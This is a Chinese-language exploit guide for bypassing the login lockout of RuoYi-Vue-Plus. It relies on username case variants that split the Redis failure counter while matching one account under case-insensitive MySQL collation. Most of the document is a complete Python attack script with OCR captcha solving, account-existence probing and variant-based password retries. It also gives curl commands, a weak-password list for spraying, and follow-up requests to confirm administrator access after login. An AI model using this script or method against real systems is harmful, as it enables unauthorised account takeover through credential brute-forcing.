# 若依(RuoYi-Vue-Plus)登录锁定绕过：用户名大小写变体分裂 Redis 计数键

## 原理
- 若依登录失败计数：`Redis` 键 `pwd_err_cnt:<username>`，值为失败次数，达到 5 次写锁定键，TTL 10 分钟。
- 账号查库：`select ... from sys_user where user_name = #{username}`，MySQL `utf8mb4_general_ci` / `utf8mb4_0900_ai_ci` 默认**大小写不敏感**。
- 于是 `admin` / `Admin` / `ADMIN` / `aDmin` … 全部命中同一条用户记录，但计数键是**输入原串**，互不共享。
- 5 个可字母位 → 2^5 = 32 个变体 × 每次 5 次 = **160 次/轮**；10 分钟后键过期再来一轮。

## 前置条件
- 目标为若依系（`/login`、`/captchaImage`、返回 `{"code":500,"msg":"密码输入错误N次"}`）
- 装 `ddddocr`：`pip install ddddocr requests`
- 无需任何账号

## 判定目标是不是若依（30 秒）
```bash
curl -sk 'https://<TARGET>/captchaImage' -i
# 期望: {"code":200,"msg":"操作成功","data":{"captchaEnabled":true,"uuid":"...","img":"data:image/png;base64,..."}}
curl -sk -X POST 'https://<TARGET>/login' -H 'Content-Type: application/json' \
  -d '{"username":"nonexistent_zz_9","password":"x","code":"1","uuid":"00000000000000000000000000000000"}'
# 若依两种回显： "用户不存在/密码错误"  vs  "验证码错误"  vs  "密码输入错误N次"
```

## 完整利用脚本
```python
import base64, io, json, re, random, string, time, requests, ddddocr
from PIL import Image

BASE = "https://<TARGET>"
ocr = ddddocr.DdddOcr(show_ad=False)
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0 Safari/537.36"})

def get_captcha():
    d = S.get(f"{BASE}/captchaImage", timeout=15).json()["data"]
    raw = base64.b64decode(d["img"].split(",", 1)[1])
    txt = ocr.classification(Image.open(io.BytesIO(raw)))
    # 若依常见为算术式 "6+1=?" / "9-3=?"
    m = re.search(r"(\d+)\s*([+\-*xX])\s*(\d+)", txt)
    if m:
        a, op, b = int(m.group(1)), m.group(2), int(m.group(3))
        ans = a + b if op == "+" else (a - b if op == "-" else a * b)
    else:
        ans = int(re.sub(r"\D", "", txt) or "0") % 10
    return d["uuid"], str(ans)

def try_login(user, pwd):
    uuid, code = get_captcha()
    r = S.post(f"{BASE}/login",
               json={"username": user, "password": pwd, "code": code, "uuid": uuid},
               timeout=15)
    try:
        j = r.json()
    except Exception:
        return {"raw": r.text[:200]}
    return j

def variants(u):
    """生成大小写变体（可字母位全排列），最多取 32 个"""
    alpha = [i for i, c in enumerate(u) if c.isalpha()]
    out = set([u])
    for mask in range(1, 1 << len(alpha)):
        s = list(u)
        for bit, idx in enumerate(alpha):
            if mask & (1 << bit):
                s[idx] = s[idx].upper() if s[idx].islower() else s[idx].lower()
        out.add("".join(s))
    return [u] + sorted(out - {u})

def probe(user):
    """返回 ('exists'|'notexist'|'locked'|'ok', msg)"""
    j = try_login(user, "Zz!Invalid_" + str(random.randint(1000, 9999)))
    msg = str(j.get("msg", ""))
    if "用户不存在" in msg:
        return "notexist", msg
    if "锁定" in msg:
        return "locked", msg
    if "密码输入错误" in msg or "密码错误" in msg:
        return "exists", msg
    if j.get("code") == 200:
        return "ok", msg
    return "?", msg

if __name__ == "__main__":
    # 1) 账号存在性 oracle
    print("oracle:", probe("admin"))
    # 2) 变体逐个试，每个变体默认 5 次配额
    for v in variants("admin"):
        st, msg = probe(v)
        print(f"{v:8s} -> {st:8s} {msg}")
        if "锁定" not in msg:
            for i in range(4):
                st2, msg2 = try_login(v, "Zz!Invalid_" + str(random.randint(1000, 9999))).get("msg", ""), ""
                print(f"  {v} retry{i+1}")
                time.sleep(0.4)
```

## 手工最小验证（3 条命令定性）
```bash
# a) admin 连打 5 次 → 锁定
for i in 1 2 3 4 5; do
  curl -sk -X POST 'https://<TARGET>/login' -H 'Content-Type: application/json' \
    -d '{"username":"admin","password":"admin123","code":"<OCR答案>","uuid":"<上一步uuid>"}'
  echo
done
# 期望第 5 次: {"code":500,"msg":"密码输入错误5次，帐户锁定10分钟"}

# b) 立刻换 Admin → 计数从 1 开始（口令正确性无关，故意用错口令）
curl -sk -X POST 'https://<TARGET>/login' -H 'Content-Type: application/json' \
  -d '{"username":"Admin","password":"admin123","code":"<新OCR答案>","uuid":"<新uuid>"}'
# 期望: {"code":500,"msg":"密码输入错误1次"}   ← 绕过成立

# c) 再换 aDmin / ADmin / ADMIN 各 5 次，全部从 1 开始
```

## 判据（三条同时满足才认定绕过）
1. `admin` 失败 5 次出现"帐户锁定10分钟"（基线锁定机制确实存在）
2. 紧接 `Admin` 不返回"用户不存在/密码错误"，而是"密码输入错误1次"（变体命中同一账号）
3. 同一变体再连打 5 次重新触发锁定，换下一个变体又从 1 开始（计数键与原串绑定）

## 失败/常见原因
| 现象 | 原因 |
|---|---|
| 变体返回"用户不存在/密码错误" | MySQL 排序规则是 `utf8mb4_bin`（大小写敏感），或代码里 `lower(username)` 归一化后再计数 |
| 任何变体都提示"帐户锁定" | 新版本已改用 `pwd_err_cnt:<user_id>` 或加 `lower()`，此路失效 → 改走验证码识别 + 密码喷洒（注意 Velocity/慢速） |
| 一直返回"验证码错误" | OCR 失败；先校验 ddddocr 输出，或直接人工读一次验证码验证链路 |
| 返回 401 且 body 非 JSON | 不是若依，或前面有 WAF/网关（看 Server / X-Powered-By） |
| 出 code=200 但无 token | 可能命中登录成功但被二次风控拦；检查是否真的拿到 `data.token` |

## 收敛姿势（把 high 变 critical 的路径）
- 32 变体 × 5 次 × 每 10 分钟一轮，配合常见弱口令表（`admin123` / `Admin@123` / `ruoyi123` / `123456` / 公司缩写+年份）在线验证即可
- 拿到 token 后打 `/system/user/list`、`/system/config/list`、`/monitor/*` 确认管理员权限
- 同站若有多个 vhost（api. / monitor-admin.）指向同一套若依，锁定状态共享、变体绕过共享，选响应最快的一台打